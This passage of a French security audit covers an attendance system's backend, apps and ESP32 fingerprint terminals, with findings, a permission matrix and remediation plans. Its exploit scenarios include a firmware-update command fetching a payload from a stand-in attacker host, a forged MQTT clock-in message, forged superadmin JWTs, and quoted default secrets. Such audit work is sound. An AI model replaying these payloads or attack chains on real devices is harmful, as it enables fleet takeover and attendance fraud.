| F77 | MOYENNE | CONFIRMÉ | Hygiène dépôt | Desktop PUBLIC `origin/main` : `.aistudio/artifacts/brain/**` (86 fichiers, 63 texte) — snapshots de code backend (config.js avec fallback JWT, authHybrid.js, authJWT.js), logs de conversation IA, captures PNG/JPG | Repo public = artefacts IA + code backend exposés ; scan strict JWT/creds sur les 63 fichiers texte : **0 secret réel détecté** ; captures d'écran **non vérifiées** (contenu visuel inconnu) | Fuite potentielle via screenshots ; image projet dégradée | Purger `.aistudio` des repo + gitignore ; vérifier les captures | S |
| F78 | FAIBLE | CONFIRMÉ | Hygiène dépôt | .gitignore Mobile+Desktop : ignore `.env*.local` mais **PAS `.env`** ; refs locales « cline checkpoint » (0f2413c, 3787e34) avec motifs sensibles (non poussées — origin/main vérifié) ; `ServerStatus.js` = 0 octet ; backend `public/assets/aistudio/` = 2 fichiers « Paste_December_05… » servis publiquement (binaires non inspectés) ; `src.rar` (327 Ko) / `src.zip` (345 Ko) commités **non inspectés** ; `pointages.db` local non inspecté ; `.bin` firmware non comparé à la source | Risque latent de commit d'un `.env` réel dans des repo PUBLICS ; ziels non vérifiés | Corriger .gitignore (`.env`), purger les ziels (rar/zip/db/bin), retirer ServerStatus vide, inspecter ou supprimer public/assets/aistudio | S |

---

## 4. Détail des constats CRITIQUE et ÉLEVÉ

### 4.1 F01+F45 — Secrets JWT : fallback codé en dur + historique git pollué
`config.js:27` : `JWT_SECRET: process.env.JWT_SECRET || 'change-moi-en-production-123456'`. Le `.env` local_effectif fait 14 caractères (faible ; valeurs non reproduites). `.env` et `pointages.db` ont été commités (b588296 « Add files via upload ») puis supprimés (75f305d, 1446720) : secrets **récupérables dans l'historique** du repo backend (404 en public → probablement privé) ; les repos Mobile/Desktop sont publics.
**Scénario** : secret faible ou fui ⇒ `jwt.sign({id, role:'superadmin'}, secret)` ⇒ take-over complet.
**Correctif** : échec dur au boot si `JWT_SECRET` absent ou < 32 caractères hors dev + rotation immédiate (JWT, MQTT, Turso, API_KEY, EMAIL) + `git filter-repo`.

### 4.2 F03+F17 — Fallback mémoire silencieux ⇒ perte de données ET prise de contrôle
`db.js:25-29` : Turso injoignable ⇒ `createClient({url:'file::memory:'})` et le serveur **démarre quand même**. En chaîne :
1. pointages écrits en RAM → perdus au prochain redémarrage Render (free) ;
2. `utilisateurs` vide ⇒ `POST /api/auth/setup` (publique, auth.js:29-34) redevient appelable ⇒ **un inconnu crée le superadmin** ;
3. `/health` répond 200 (`isReady()`=true en mémoire) ⇒ invisible pour un monitoring.
**Correctif** : mémoire uniquement si `TURSO_DATABASE_URL` absent ET `NODE_ENV=development` ; sinon exit(1). Setup verrouillé par jeton one-shot.

### 4.3 F21+F22+F53 — Intégrité du pointage QR/GPS : décisions falsifiables côté client
- **Heure** : `pointages.js:21-48` accepte 5 alias d'horodatage client, sans borne ; `recu_le` stocké mais jamais opposé. *Scénario* : `{"employe_id":"moi","horodatage":"hier T07:58"}` ⇒ zéro retard.
- **Géofence** : `sites.latitude/longitude/rayon_metres` (db.js:39) jamais comparés côté serveur (pointages.js:362-371 stocke sans vérifier). Haversine + rejet hors-site + détection mock + plafond 150 m : 100 % client (QrCodeModuleScreen.js:746-775).
- **QR statique** : `TSQR|{ent}|{site}` sans secret ni TTL (deviceGeo.js:102-104) ⇒ photo rejouable ; `accuracy`/`is_mocked`/`device_id`/`qr_token` envoyés mais **ignorés** par le backend (F56).
**Correctif (pseudo)** : borner `|now−dateIso| ≤ 5 min` en ligne / 72 h hors-ligne ; haversine serveur vs rayon (+accuracy) ; stocker distance/accuracy/qr_token ; QR signé HMAC avec date.

### 4.4 F44 — Aucune sauvegarde de la base de production
`backup.yml:24-30` : cron quotidien 2h UTC → `node backup-github.js` (**fichier inexistant**, supprimé au commit 48e12b6) avec `secrets.MONGO_URI` (base Turso depuis c1154ac). Le workflow échoue chaque nuit. Turso free ne garantit pas de snapshots : suppression accidentelle, corruption, ou chaîne F03+F17 = **perte définitive** de pointages/présences/consentements.
**Correctif coût 0** : job GH Actions `turso db dump` (ou export @libsql/client) → artifacts GitHub (90 j) + restauration **testée et documentée** mensuellement.

### 4.5 F51+F52 — Paie : moteur et données 100 % côté client
`payrollCalc.js` (730 l. : mensuel/hebdo/horaire/tâche, majorations fériées ×1/1,5/2, heures sup seuil 40 h ×1,25, retenues retard full/excess) + `payrollStore.js` (modes de rémunération, tâches, paramètres RH, justifications locales) ne vivent que dans SecureStore/AsyncStorage. Le backend ne persiste ni `taux_penalite_retard` (colonne inexistante), ni tâches, ni paramètres RH ; le client lit `emp.mode_remuneration` que le serveur ne renvoie jamais (colonne `type_remuneration`) → mode serveur ignoré après rechargement (EmployesScreen.js:585).
**Scénarios** : téléphone perdu ⇒ config paie perdue ; deux appareils ⇒ deux paies différentes ; litige ⇒ aucune trace serveur.
**Correctif** : tables `payroll_settings`, `employee_payroll`, `tasks` ; calcul serveur versionné ; exports PDF serveur.

### 4.6 F58+F62 — Consentements et PV d'installation : nulle part côté serveur
`complianceStore.js:212,278,382,461` poste vers `/api/employes/:id/consentement` et `/api/installations-pv` ; grep backend = **aucune occurrence** ⇒ sync échoue en silence (`catch { synced=false }`). Consentement signé (clauses `2026-12-v1`, SVG, hash) et PV n'existent que sur l'appareil (AsyncStorage clair), avec SHA-256 **maison** (76-172) calculé côté client (non prouvant face à un client modifié).
**Correctif** : routes+tables `consentements`/`installations_pvs` (scope entreprise, horodatage + hash recalculés serveur, logAction) + `expo-crypto`.

### 4.7 Constats ÉLEVÉ — scénarios d'exploitation synthétiques
- **F02+F18+F19 (aucun rate-limit)** : brute-force `/auth/login` (illimité), `/auth/reset-password` (code 6 chiffres = 10⁶, TTL 15 min, stocké en clair, sans compteur de tentatives) ; `/auth/forgot-password` a une réponse anti-énumération ✅ mais le hash en clair reste cassant. BIOS : `Math.random()` non CSPRNG + pas de limite sur `POST /pointeuses`. → `express-rate-limit` (5/min login+reset, 10/h forgot, 20/h BIOS) + `crypto.randomInt` + hash du code reset.
- **F04+F24 (confiance IoT)** : cred MQTT **partagés** par tout le parc (mqtt.js:27-33) + `template_hash` = ID de slot `FP0042` (utils.js:25-28) : avec les cred broker, publier `{"template_hash":"FP0001"}` sur `core/biometric/sensor/BIOS-123456/event` ⇒ pointage **accepté** au nom de l'employé du slot 1, sans doigt. Le match biométrique est 100 % côté appareil. → ACL EMQX par appareil (identité = serial) ou HMAC par pointeuse.
- **F05+F29 (enrôlements)** : `handleEnrollmentResult` ne vérifie ni propriété du serial ni expiration (seul `status==='done'` est ignoré, handlers.js:286) ; l'expiration n'est appliquée que lors de demandes/consultations ultérieures. → `enr.serial===serial && expire_le>now` avant tout update.
- **F10 (clé API = superadmin)** : `x-api-key` valide ⇒ `scope.all` (authHybrid.js:10-21). Collection Postman sans clé (variable vide ✅) mais ne jamais la diffuser ; la tourner (F45).
- **F20 (FOTA)** : `{"action":"fota","url":"http://attaquant.evil/fw.bin","md5":"<le sien>"}` — seule la forme est validée (pointeuses.js:666-688) ⇒ firmware malveillant sur tout le parc si un compte `gerer_pointeuses=2` est compromis. → allowlist OTA + signature ed25519.
- **F23+F59 (licences & fonction morte)** : `requireModule` utilisé 1 seule fois (employes.js:799) ; `POST /pointages/mobile` sans module ni contrôle plateforme (UA sniff côté client, platform.js) ⇒ module non licencié utilisable, QR pointable depuis Desktop/Web ; `enroll-mobile`/révocation : routes absentes. → requireModule + plateforme vérifiée serveur ; implémenter ou retirer.
- **F30 (permissions admin)** : `PUT /admin/utilisateurs/:id/permissions` (admin.js:406-455) sans contrôle de portée de la cible ni whitelist : un porteur de `gerer_utilisateurs=2` (override) peut octroyer toute permission à tout utilisateur, **y compris d'une autre entreprise**. → cible dans le scope + whitelist + pas d'auto-élévation.
- **F37 (tenant archivé)** : archiver entreprise/site ne coupe aucun accès (currentUser + handlers ignorent le statut) → vérifier `statut='actif'` partout.
- **F50 (pagination)** : mobile `page/offset` vs backend `limit/skip` ⇒ `listAll` plafonne à 500 pointages ⇒ rapports/exports incomplets.
- **F57 (idempotence)** : aucun `event_id` client ; file hors-ligne rejouée après timeout ambigu ⇒ doublons. → UUID dès la mise en file.
- **F60 (duplication divergente)** : 11/13 fichiers « partagés » diffèrent Mobile↔Desktop (exportReports 251 l., complianceStore 345 l., deviceGeo 187 l., payrollStore 82 l., payrollCalc 6 l.) ⇒ même employé, paie/rapports différents selon l'app. → monorepo + package core.

### 4.8 Firmware ESP32 (F66→F70) — chaîne de confiance rompue de bout en bout *(ajout 2026-12-15, firmware audit)*

**Chaîne d'attaque (confirmée par lecture croisée firmware ↔ backend)** :
1. **Identité sans secret** : le boîtier s'identifie par `BIOS-<6 chiffres>` saisi dans le portail captif (WiFiManagerOTA.h:123-127). Le backend génère ce code (`Math.random()`, F19) et l'enregistre dans `bios_pairing_code` — colonne **jamais comparée à quoi que ce soit** (pointeuses.js:92 et 728 = seules écritures ; grep backend : 0 vérification). Les cred MQTT sont saisis une fois dans le portail et partagés par tout le parc (config.h:57-61, user `pointage_faycal`), stockés en clair dans le NVS (WiFiManagerOTA.h:99-100).
2. **« Biométrie » = numéro de slot** : le AS608 fait le match localement ; l'appareil n'émet que `{"template_hash":"FP0042"}` (presenseFP.ino:137-144), sans aucune preuve cryptographique. Le backend mappe slot→employé (handlers.js:62-75).
3. ⇒ **Tout détenteur des cred MQTT** (extraits du flash d'un seul boîtier, ou via F45/F68) peut : falsifier un pointage pour n'importe quel employé de n'importe quelle pointeuse (F66) ; s'enrôler **dans un slot existant** via CMD_ENROLL qui supprime le doigt légitime (« plateforme fait foi », .ino:417-421, F70) ; vider le capteur (CMD_DELETE_ALL) ; bricker (CMD_RESET → resetConfig) ; ou flasher un firmware malveillant (F67 : `setInsecure()` fota.h:181, http:// accepté fota.h:182, MD5 fourni dans le même canal MQTT que l'URL — donc contrôlé par l'attaquant).
4. **Vecteur réseau local** : le serveur web (`/save`, `/ota/upload` sans auth **ni hash**, `/status`) tourne **aussi en mode station** sur le Wi-Fi du site (WiFiManagerOTA.h:524-530, 410-487) ⇒ prise de contrôle sans contact physique (F68). Mot de passe AP « 1234567890 » affiché sur l'OLED (.ino:852).

**Fiabilité (F69)** : pointage live = publish QoS 0, attente 5 s (`LIVE_RESPONSE_WINDOW_MS`), **aucun retry ni repli offline** sur timeout (.ino:763-766, 639-646) ⇒ pendant un cold start Render (> 5 s), le pointage est perdu sans que l'employé reçoive aucun retour.

**Correctifs (ordre : F67 → F66 → F68 → F69/F70)** :
- FOTA : HTTPS-only avec le CA déjà embarqué pour MQTT (`setSecure(MQTT_CA_CERT)` existe déjà dans mqtt.h:42-45), signature ed25519 vérifiée avant `Update.end()`, SHA256 au lieu de MD5.
- Identité par appareil : auth EMQX (clientId=serial + mot de passe propre par boîtier) + ACL `publish/subscribe` limités à `core/biometric/sensor/{serial}/#` ; le code BIOS devient un **secret d'appairage one-shot** prouvé au premier contact puis invalidé.
- Portail : authentification par jeton d'appairage, `setupWebServer()` désactivé en mode station, `/ota/upload` supprimé ou signé.
- Live : QoS 1 + repli automatique vers la file offline sur timeout + fenêtre adaptative (sondage `/health` au démarrage).

---

## 5. Matrice Route × Rôle × Permission (Phase 2)

### 5.1 Rôles et permissions par défaut (seeds db.js:359-396 ; `*` = réécrit à CHAQUE boot par le « socle », F09)

| Rôle | Permissions (niveau 0/1/2) | Portée |
|---|---|---|
| superadmin | toutes = 2 (bypass total, permissions.js:13) | toutes (`all:true`) |
| admin | gerer_employes 2 · voir_pointages 1 · gerer_horaires 2 · gerer_jours_feries 2 · voir_pointeuses 1 · gerer_sites 2 · gerer_departements 2 · gerer_entreprises 2* · creer_sites 0* · voir_presences 1 · gerer_presences 2 | son entreprise (± sites) |
| rh | gerer_employes 2 · voir_pointages 1 · gerer_horaires 1 · gerer_jours_feries 1 · gerer_sites 2 · gerer_departements 2 · gerer_entreprises 1* · creer_sites 0* · voir_presences 1 · gerer_presences 2 | **toujours** « sites » (currentUser.js:69) |
| technicien | gerer_pointeuses 2 · voir_pointages 1 · voir_pointeuses 1 · gerer_entreprises 1 | entreprises confiées ; **bypass requireModule** |
| employe | voir_pointages 1 · voir_presences 1 · justifier_mes_presences 1 (**jamais vérifiée — F65**) | sa fiche employé |

Règles transverses : rôle `employe` refusé par `requirePermission` (permissions.js:19-21) ; surcharges individuelles en priorité absolue (permissions.js:24-41) ; superadmin/technicien exemptés de licences (requireModule.js:6-13).

### 5.2 Routes (Auth = authHybrid sauf mention ; ⚠ = constat) — suite 1/3

| Route | Permission (niveau) | Module | Scope | Constats |
|---|---|---|---|---|
| GET `/` · `/health` | publique | — | — | ⚠ F03 : /health ne détecte pas le fallback mémoire |
| POST `/api/auth/setup` | **publique** (si table vide) | — | — | ⚠ **F17** |
| POST `/api/auth/login` | publique | — | — | ⚠ **F02/F18** rate-limit absent |
| POST `/api/auth/forgot-password` · `/reset-password` | publiques | — | — | ⚠ **F18** |
| `/api/auth/*` (logout, change-password, me, me/permissions, me/modules, me/scope) | authJWT | — | soi-même | ✓ |
| POST/DELETE `/api/notifications/register` | authJWT | — | soi-même | ⚠ FAIBLE : conflit `expo_push_token` ⇒ transfert de propriété au dernier enrôlé (notifications.js:21-24) |
| POST `/api/entreprises` | creer_entreprise 2 + blocklist admin/rh/gerant | — | — | ⚠ F38 |
| GET `/api/entreprises` · `/:id` | gerer_entreprises 1 | — | ✓ | ✓ |
| PUT · DELETE `/api/entreprises/:id` | gerer_entreprises 2 | — | ✓ canManage | ⚠ F37 |
| POST `/api/sites` | creer_sites 2 + blocklist | — | ✓ canManage | ✓ |
| GET `/api/sites` · `/:id` | **aucune** | — | ✓ | ⚠ **F39** |
| PUT · DELETE `/api/sites/:id` | gerer_sites 2 | — | ✓ canSite | ⚠ F37 |

### 5.2 Routes — suite 2/3

| Route | Permission (niveau) | Module | Scope | Constats |
|---|---|---|---|---|
| POST `/api/departements` | gerer_departements 2 | — | ✓ canSite | ✓ + log |
| GET `/api/departements` | **aucune** | — | ✓ scope | ⚠ **F39** |
| PUT · DELETE `/api/departements/:id` | gerer_departements 2 | — | ✓ canSite | ⚠ F41 (pas de log) |
| POST `/api/pointeuses` | generer_bios 2 | biometrie **non requis** ⚠ | ✓ canSite | ⚠ **F19** (Math.random, pas de rate-limit) · ⚠ F23 |
| GET `/api/pointeuses` · `/:id` | voir_pointeuses 1 | — | ✓ scope / canSite | ⚠ **F25** (bios_pairing_code exposé) · pas de pagination |
| PUT · DELETE `/api/pointeuses/:id` | gerer_pointeuses 2 | — | ✓ canSite | ✓ + log |
| POST `/api/pointeuses/:id/commande` | gerer_pointeuses 2 | — | ✓ canSite | ⚠ **F20** (FOTA : URL libre + MD5) · ✓ log |
| POST `/api/pointeuses/:id/reset-bios` · `/purge-orphans` · `/sync-empreintes` | gerer_pointeuses 2 | — | ✓ canSite | ✓ + log |
| GET `/api/pointeuses/:id/empreintes` | voir_pointeuses 1 | — | ✓ canSite | ✓ (template_hash = slot ⇒ F24) |
| POST `/api/employes` | gerer_employes 2 | — | ✓ canSite | ✓ batch atomique + log · ⚠ F34 (mdp en réponse) |
| GET `/api/employes` | gerer_employes 1 (ou employé soi-même) | — | ✓ scope | ✓ · ⚠ N+1 (3 subqueries/ligne) |
| GET `/api/employes/:id` | gerer_employes 1 | — | ✓ canSite | ✓ |
| PUT `/api/employes/:id` | gerer_employes 2 | — | ✓ canSite | ⚠ F36 (horaire non atomique) |
| DELETE `/api/employes/:id` (archive) | gerer_employes 2 | — | ✓ canSite | ⚠ **F33** (compte/sessions non coupés) |
| POST `/api/employes/:id/empreintes` | gerer_employes 2 | **biometrie ✓** (seul requireModule du backend) | ✓ canSite | ✓ max_fingers respecté |
| DELETE `/api/employes/:id/empreintes/:serial/:finger` | gerer_employes 2 | — | ✓ canSite | ⚠ pas de logAction (action biométrique sensible) |
| POST `/api/employes/:id/enroll` | gerer_employes 2 | check inline biometrie/rfid ✓ | ✓ canSite | ⚠ F05/F29 (retour MQTT non contrôlé) |
| GET `/api/enrollments` · `/:enrollment_id` | gerer_employes 1 | — | ✓ scope / canEntreprise | ✓ |
| POST `/api/employes/:id/horaire` | gerer_employes 2 | — | ✓ canSite | ⚠ F36 |

### 5.2 Routes — suite 3/3

| Route | Permission (niveau) | Module | Scope | Constats |
|---|---|---|---|---|
| GET `/api/pointages` | voir_pointages 1 (ou employé soi-même) | — | ✓ scope + employé forcé | ✓ pagination limit/skip |
| POST `/api/pointages/mobile` | voir_pointages 1 (ou employé soi-même) | **AUCUN** ⚠ | partiel (canSite cible) | ⚠ **F21/F22/F23/F53/F56/F57/F27** |
| GET `/api/presences` | voir_presences OU gerer_presences ≥1 (ou employé/superadmin) | — | ✓ scope | ⚠ **F32** (N+1, écrit sur un GET) |
| POST `/api/presences/recalculer` | gerer_presences 2 | — | ✓ scope | ✓ (lourd : 31 j × N séquentiel) |
| POST `/api/presences/:employe_id/:date/justifier` | employé **soi-même uniquement** | — | ✓ | ✓ + log + push |
| PUT `/api/presences/:employe_id/:date/justifier` | gerer_presences 2 (employé refusé) | — | ✓ canSite | ✓ + log + push · ⚠ F36 |
| GET `/api/horaires` | gerer_horaires 1 | — | ✓ canEntreprise | ✓ |
| POST/PUT/DELETE `/api/horaires[/:id]` | gerer_horaires 2 | — | ✓ canEntreprise | ⚠ F41 (pas de log) |
| GET `/api/jours-feries` | **aucune** | — | ✓ scope | ⚠ F39 |
| POST `/api/jours-feries` | gerer_jours_feries 2 | — | ✓ canEntreprise/canSite | ✓ + log |
| POST `/api/jours-feries/generer` | gerer_jours_feries 2 | — | ✓ canManage | ⚠ pas de log · ⚠ F43 (`total_fetes`) |
| DELETE `/api/jours-feries/:id` | gerer_jours_feries 2 | — | ✓ | ✓ + log (hard delete) |
| GET `/api/admin/utilisateurs` | gerer_utilisateurs 1 | — | ✓ scope | ✓ |
| PUT `/api/admin/utilisateurs/:id` | gerer_utilisateurs 2 | — | ✓ canManage | ✓ rôles protégés · révocation sessions · log |
| PUT `/api/admin/utilisateurs/:id/sites` | gerer_utilisateurs 2 | — | ✓ canManage | ✓ + log |
| PUT `/api/admin/utilisateurs/:id/entreprises` | **superadmin explicite** | — | — | ✓ + log |
| GET/PUT/DELETE `/api/admin/utilisateurs/:id/permissions[/:perm]` | gerer_utilisateurs 2 | — | **cible non contrôlée** ⚠ | ⚠ **F30** |
| GET/PUT/DELETE `/api/admin/entreprises/:id/modules[/:code]` | gerer_modules 1/2 | — | **aucun** ⚠ | ⚠ **F31** · ✓ log |
| GET `/api/admin/logs` | gerer_utilisateurs 1 | — | ✓ scope | ✓ |
| GET `/api/admin/stats` | gerer_utilisateurs 1 | — | **NON (compteurs globaux tous tenants)** ⚠ | ⚠ **F31** |
| POST `/api/admin/entreprises/:id/reset-pointages` | gerer_entreprises 2 + **superadmin explicite** | — | — | ✓ + log (destructif journalisé) |
| MQTT `core/biometric/sensor/+/event` | cred broker **partagés** ⚠ | — | serial du topic seul | ⚠ **F04/F24/F05/F29** |

**Constat transversal Phase 2** : l'IDOR classique (ID changé dans l'URL) est bien contré sur la quasi-totalité des routes (canSite / canManageEntreprise / scopeWhere paramétré + filtres d'URL additifs au périmètre). Exceptions : **F30** (permissions admin sans contrôle de cible), **F31** (stats/modules sans scope), **F39** (GET sans permission), **F33** (employé archivé encore accepté), **F37** (tenant archivé toujours opérationnel), **F11** (RFID global si pointeuse sans entreprise), **F23** (licences non appliquées sur le pointage mobile).

| F65 | FAIBLE | CONFIRMÉ | RBAC/Flag mort | db.js:387 + presences.js:277-279 | Permission `justifier_mes_presences` seedée mais **jamais vérifiée** par un middleware (la route employé utilise requireOwnJustificationRequest) | Matrice de droits trompeuse UI↔serveur | La vérifier ou la retirer des seeds | S |

---

## 6. Incohérences de nommage et de contrats d'API (Phase 1)

1. **Rôle fantôme `gerant`** : blocklists entreprises.js:19, sites.js:14, pushNotifications.js:68 — rôle inexistant (5 rôles : superadmin/admin/rh/technicien/employe).
2. **Préfixe serial obsolète `BIO-`** dans GUIDE-API.md vs `BIOS-\d{6}` imposé (utils.js:50, handlers.js:490).
3. **Résidus MongoDB** : backup.yml (entièrement), scripts/migrate-phase2.js, test-bios-reject.js — base Turso depuis c1154ac.
4. **App de vocabulaire** dans Mobile/src et Backend/App_code : `words.json`, `curriculum.ts`, `srsEngine.ts`, `levelTestEngine.ts`, `aiService.ts`, `speechService.ts`, `ChatScreen/SessionScreen/ReviewScreen/PlacementFlow/WordsScreen`, entrées orphelines `src/main.tsx`+`src/App.tsx` (entrée réelle : `index.js`→`App.js`).
5. **Coquille de contrat** `total_fetes` (joursFeries.js:194).
6. **Champs client↔serveur divergents** : `retard_minutes` vs `retard_min` ; `device_type` vs `type_appareil` (AuthContext.js:117, registry.js:93) ; `mode_remuneration` vs `type_remuneration` ; pagination `page/offset` vs `limit/skip` — **F50**.
7. **Trois jeux de statuts** : `statut_presence` (normal/retard) vs `presences_jour.statut` (present/retard/absent/ferie/ferie_travaille/repos/justifie) vs libellés client (« Férié travaillé ») — mapping fragile (F55).
8. **QR** : `TSQR|`/`TSEMP|` émis par le mobile jamais compris par le parseQrPayload serveur (pointages.js:63-87 : JSON/UUID/`site:`/`emp:`/`rfid:`/`matricule:`) ; le serveur ne voit que des champs déjà parsés.
9. **Aliases tolérés** : normalizeMethode (qr/qr_code, rfid/nfc/badge, mobile/gps/manuel) et normalizeRole/normalizeModuleCode (employee/super_admin/administrateur, bio) = traces d'anciens contrats flous.
10. **Formes de réponse incohérentes** (lignes brutes vs `{success,…}`) ; client défensif `data?.pointages || data?.items || data?.data` (pointages/api.js:16-20) ; pas de versioning (`/api` sans v1).
11. **Nommage mixte FR/EN** : colonnes/routes FR (`cree_le`, `/presences`) vs code EN (`routeMessage`) ; `joursFeries.js` exposé en `/jours-feries`.
12. **Vocabulaire concurrent** : pointeuse / borne / terminal / BIOS / équipement (registry.js:44-49).
13. **Son** : `attendance-alert.wav` (serveur) vs `attendance_alert.wav` (app.json:62) — F47.
14. **Paie** : devise en dur « FCFA » (EmployesScreen.js:2530) alors que les RH settings portent une devise ; `mode_paiement`/`type_remuneration` jamais relus par le moteur client (F52).

---

## 7. Points positifs à conserver

1. **SQL 100 % paramétré** (args bindés) sur toutes les routes lues — aucune injection détectée.
2. **scope.js fail-closed** : périmètre vide ⇒ `1=0` ; placeholders générés ; filtres d'URL additifs au périmètre.
3. **currentUser relu à chaque requête** (rôle/portée/statut frais), compte `desactive` rejeté.
4. **Révocation serveur des sessions** (table `sessions`, hash SHA-256) + révocation auto au changement de mot de passe et à la désactivation (admin.js:165-171).
5. **JWT dans expo-secure-store** (Keychain/Keystore) ; profil rechargé au démarrage.
6. **bcrypt (10 rounds)** ; réponse anti-énumération sur forgot-password.
7. **Dédup DB sur `event_id`** (index unique partiel) + conflit géré gracieusement (handlers.js:244-252) — idempotence serveur présente, clients ne l'utilisent pas (F57).
8. **`presences_jour` UNIQUE(employe_id,date)** + upsert **préservant la justification RH**.
9. **Journal d'audit `logs_activite`** (qui/quoi/ip/détails) sur la majorité des routes sensibles, consultable par scope.
10. **MQTT TLS 8883**, reconnect propre, clientId aléatoire par instance.
11. **Electron** : contextIsolation ✓ sandbox ✓ nodeIntegration:false ✓ permission handler restrictif ✓ single-instance ✓ DevTools en dev uniquement ✓.
12. **Push Expo** : dédup par `alert_key`+utilisateur, nettoyage `DeviceNotRegistered`, préférences son/présence par appareil.
13. **Employé+compte créés en `batch()` atomique** avec mot de passe CSPRNG (employes.js:265-307).
14. **Pagination serveur plafonnée** (500) + fenêtres 31 j sur présences/recalcul.
15. **Matrice de 18 permissions identique** seeds serveur ↔ `config/permissions.js` client.
16. **Empreintes orphelines détectées + purge** (base et capteur).
17. **Enrollments expirés marqués** à chaque nouvelle demande (employes.js:1112,1201).
18. **Anti-passback** sur les deux chemins (MQTT + mobile), configurable par entreprise.
19. **Concept d'intégrité** consentements/PV (hash + version de clauses) — intention bonne, exécution incomplète (F58/F62).
20. **Jours fériés Burkina automatiques** (date-holidays, type public) + génération par année.
21. **File offline appareil idempotente** (bonus firmware) : LittleFS persistante (5 000 records), attente NTP (30 s) avant flush, reconstruction d'horloge approchée par uptime, `event_id` déterministe ⇒ pointages ESP32 dédupliqués côté serveur (contrairement au mobile, F57).
22. **Gabarits biométriques qui ne quittent jamais le capteur AS608** : ni ESP32 ni serveur ne stockent de gabarit — confidentialité biométrique par conception (seul le n° de slot circule).
23. **TLS MQTT avec CA DigiCert embarqué et vérifié** (ca_cert.h + mqtt.h:42-45 + isSecure=true .ino:284-285) — la connexion broker vérifie bien le CA (contrairement à la FOTA, F67).
24. **Contrat backend↔firmware 100 % aligné** : les 13 codes CMD identiques (config.h:105-117 = config.js:43-57), capacité 162 (config.h:79 = FP_CAPACITY), heartbeat 45 s < ONLINE_WINDOW 150 s, format SET_NAME `id=name;…` respecté, acks delete/fota présents.
25. **Échappement HTML/JS du portail captif** (WiFiManagerOTA.h:59-87) — pas de XSS réfléchi sur le portail.
26. **FOTA robuste côté mécanique** (hors authenticité) : MD5 exigé, comparaison de versions sans downgrade, streaming avec `yield()`, `Update.abort()` en cas d'échec, résultat remonté après redémarrage.
27. **Gestion énergie soignée** : WAK GPIO auto-détecté (polling capteur coupé), veille OLED 30 s, animations non bloquantes, watchdog reboot si inactivité.
28. **Anti-doublon à l'enrôlement** : détection du doigt déjà enregistré (confidence ≥ 60, fingerprint.h:380-387) + contrôle de slot occupé.

---

## 8. Plan de remédiation priorisé (3 vagues)

### Vague 1 — « avant tout client payant » (bloqueurs)

**1a. Correctifs immédiats (effort S, sans dépendance), dans l'ordre :**
1. **F45+F01** : tourner tous les secrets (JWT, MQTT, Turso, API_KEY, EMAIL) ; exiger JWT_SECRET ≥32 caractères (échec dur) ; purger l'historique git (filter-repo) ; vérifier que `pointeuse-backend` est privé.
2. **F03+F17** : échec dur si Turso défini mais injoignable (prod) ; verrouiller `/auth/setup` (jeton SETUP_TOKEN one-shot).
3. **F44** : dump Turso quotidien via GH Actions + **test de restauration mensuel documenté** (prérequis à toute migration).
4. **F02** : helmet + CORS whitelist + `express-rate-limit` (login 5/min, reset 5/min, forgot 10/h, POST /pointeuses 20/h) + `express.json({limit})`.
5. **F18** : hasher le code reset + compteur de tentatives (3) + invalidation après usage.
6. **F19** : `crypto.randomInt` pour les codes BIOS. 7. **F25** : retirer `bios_pairing_code` des réponses GET.
8. **F33** : à l'archivage employé → désactiver le compte + supprimer les sessions.
9. **F37** : `loadCurrentUser` + `handleScan` vérifient `statut='actif'` entreprise/site.
10. **F30** : PUT permissions → cible dans le scope + whitelist des permissions + pas d'auto-élévation.
11. **F05+F29** : `enrollment_result` → vérifier serial propriétaire + `expire_le`.
12. **F57** : clients : générer un `event_id` UUID pour chaque pointage mobile/file hors-ligne.
13. **F50** : aligner la pagination (client `skip/limit` ou alias serveur `offset/page`).
14. **F47** : aligner le nom du son de notification. 15. **F09** : socle → `INSERT OR IGNORE` (supprimer l'`ON CONFLICT DO UPDATE`).

**1b. Correctifs structurant (effort M) :**
16. **F21+F22+F53** : géofence serveur (haversine vs rayon_metres, tolérance accuracy), bornes d'horodatage (5 min en ligne / 72 h hors-ligne), stocker accuracy/distance/qr_token ; QR signé HMAC+date ou à TTL court.
17. **F23** : `requireModule('qrcode'/'rfid')` sur POST /pointages/mobile + contrôle plateforme vérifié serveur.
18. **F04+F24** : ACL EMQX par appareil (identité = serial, publish sur son seul topic) ou secret par pointeuse + HMAC ; journaliser event_id.
19. **F20** : allowlist d'hébergeur FOTA + signature ed25519 du firmware.
20. **F32+scheduler** : GET /presences en lecture batch (pas de recalcul par ligne ; recalcul en POST/job) ; scheduler 60 s → 5-15 min avec requêtes groupées (quota Turso).
21. **F31** : scope sur /admin/stats et /admin/entreprises/:id/modules.

**Dépendances** : 3 avant 15 et toute migration de schéma ; 16 avant toute commercialisation « QR géolocalisé » ; 18 nécessite l'accès admin EMQX ; 12 avant 16 (preuve d'idempotence).

**Complément firmware (audit ESP32 du 2026-12-15)** — à insérer en vague 1, dans l'ordre :
- **F67 d'abord** (backdoor FOTA) : HTTPS-only + CA embarqué (mécanisme déjà présent dans mqtt.h), signature ed25519, SHA256, allowlist d'hébergeur. Sans dépendance.
- **F66+F70** (identité appareil) : auth EMQX par boîtier + ACL par serial ; code BIOS = secret d'appairage one-shot ; commandes signées. Dépend de Q7 (administration EMQX).
- **F68** (portail) : auth par jeton d'appairage, serveur web éteint en mode station, `/ota/upload` retiré ou signé.
- **F69** (fiabilité live) : QoS 1 + repli file offline sur timeout + fenêtre adaptative.
- **F72** (heartbeat) : UPDATE allégé (last_seen seul) ou intervalle 3-5 min (quota Turso).

### Vague 2 — « avant mise à l'échelle »
22. **F51+F52** : modèle paie serveur (`payroll_settings`, `employee_payroll`, `tasks`), calcul serveur versionné, exports PDF serveur.
23. **F58+F62** : consentements/PV côté serveur (tables, routes, hash recalculé serveur) + `expo-crypto` (supprimer le SHA-256 maison).
24. **F12+F13+F60** : purger le code mort (vocabulaire, expo-mobile×2, App_code, src.rar/zip, .aistudio) ; monorepo + package `@talentsphere/core` (paie, géo, enums, contrats).
25. **Base de données** : clés étrangères, migrations versionnées (remplacer les ALTER au démarrage ; F06), montants en entiers (F07).
26. **F54+F59** : registre `mobile_devices` + implémenter ou retirer l'enrôlement mobile.
27. **Tests** : RBAC (matrice §5), présence/retard (nuit, fériés, heure d'été), paie, isolation tenants ; CI lint+test sur les 3 repos (F64).
28. **Observabilité** : logs structurés, /health reflétant le vrai mode DB, alerte cold-start (cron GH Actions sur /health).
29. **F61** : signature de code Electron (ou décision documentée de ne pas signer).

### Vague 3 — « confort / maintenance »
30. Nommage (§6) : gerant, total_fetes, BIO-, MongoDB résiduel.
